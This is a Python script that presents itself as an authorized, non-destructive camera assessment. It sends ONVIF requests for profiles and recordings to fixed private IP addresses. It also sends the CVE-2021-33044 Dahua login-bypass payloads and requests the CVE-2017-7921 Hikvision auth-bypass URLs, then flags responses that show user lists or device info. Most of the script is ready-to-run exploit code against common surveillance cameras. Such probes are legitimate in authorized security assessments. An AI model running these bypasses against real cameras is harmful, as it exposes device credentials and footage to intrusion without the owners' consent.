#!/usr/bin/env python3
"""Authorized, non-destructive ONVIF authorization and historical CVE probes."""

import concurrent.futures
import json
import urllib.error
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
OUT = ROOT / "raw" / "active"
OUT.mkdir(parents=True, exist_ok=True)
DAHUA = ["172.16.2.0", "172.16.2.199"]
HIKVISION = ["172.16.0.55", "172.16.3.44"]


def soap(action, namespace, inner=""):
    return (
        '<?xml version="1.0" encoding="utf-8"?>'
        '<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope">'
        f'<s:Body><{action} xmlns="{namespace}">{inner}</{action}></s:Body>'
        '</s:Envelope>'
    )


def request(job):
    kind, ip, path, body, content_type = job
    url = f"http://{ip}{path}"
    data = body.encode("utf-8") if body is not None else None
    headers = {"User-Agent": "authorized-camera-assessment/1.0"}
    if content_type:
        headers["Content-Type"] = content_type
    req = urllib.request.Request(url, data=data, headers=headers, method="POST" if data else "GET")
    result = {"kind": kind, "ip": ip, "url": url, "request_body": body}
    response = None
    try:
        response = urllib.request.urlopen(req, timeout=12)
    except urllib.error.HTTPError as error:
        response = error
    except Exception as error:
        result["error"] = f"{type(error).__name__}: {error}"
        return result
    content = response.read(1024 * 1024)
    result["status"] = response.status
    result["headers"] = dict(response.headers.items())
    result["body_text"] = content.decode("utf-8", errors="replace")
    result["body_bytes"] = len(content)
    response.close()
    return result


def main():
    jobs = []
    for ip in DAHUA:
        onvif_jobs = [
            ("onvif-media1-get-profiles", "/onvif/media_service", soap("GetProfiles", "http://www.onvif.org/ver10/media/wsdl")),
            ("onvif-media2-get-profiles", "/onvif/media2_service", soap("GetProfiles", "http://www.onvif.org/ver20/media/wsdl")),
            ("onvif-get-recordings", "/onvif/recording_service", soap("GetRecordings", "http://www.onvif.org/ver10/recording/wsdl")),
            ("onvif-get-recording-summary", "/onvif/search_service", soap("GetRecordingSummary", "http://www.onvif.org/ver10/search/wsdl")),
        ]
        for kind, path, body in onvif_jobs:
            jobs.append((kind, ip, path, body, "application/soap+xml; charset=utf-8"))

        payloads = [
            ("CVE-2021-33044-netkeyboard", {
                "id": 1,
                "method": "global.login",
                "params": {
                    "authorityType": "Default",
                    "clientType": "NetKeyboard",
                    "loginType": "Direct",
                    "password": "Not Used",
                    "passwordType": "Default",
                    "userName": "admin",
                },
                "session": 0,
            }),
            ("CVE-2021-33044-direct-blank", {
                "method": "global.login",
                "params": {
                    "userName": "admin",
                    "password": "",
                    "clientType": "Web3.0",
                    "loginType": "Direct",
                },
                "id": 0,
                "session": 0,
            }),
        ]
        for kind, payload in payloads:
            jobs.append((kind, ip, "/RPC2_Login", json.dumps(payload), "application/json"))

    for ip in HIKVISION:
        for path in ("/Security/users?auth=YWRtaW46MTEK", "/System/deviceInfo?auth=YWRtaW46MTEK"):
            jobs.append(("CVE-2017-7921-read-only", ip, path, None, None))

    with concurrent.futures.ThreadPoolExecutor(max_workers=4) as executor:
        results = list(executor.map(request, jobs))

    (OUT / "authorized-active-probes.json").write_text(json.dumps(results, indent=2) + "\n", encoding="utf-8")
    for result in results:
        body = result.get("body_text", "")
        markers = []
        for marker in ("GetProfilesResponse", "GetRecordingsResponse", "GetRecordingSummaryResponse", '"result":true', '"result": true', "<userList>", "<deviceInfo>"):
            if marker in body:
                markers.append(marker)
        print(result["kind"], result["ip"], result.get("status", result.get("error")), ",".join(markers), "bytes=" + str(result.get("body_bytes", 0)))


if __name__ == "__main__":
    main()
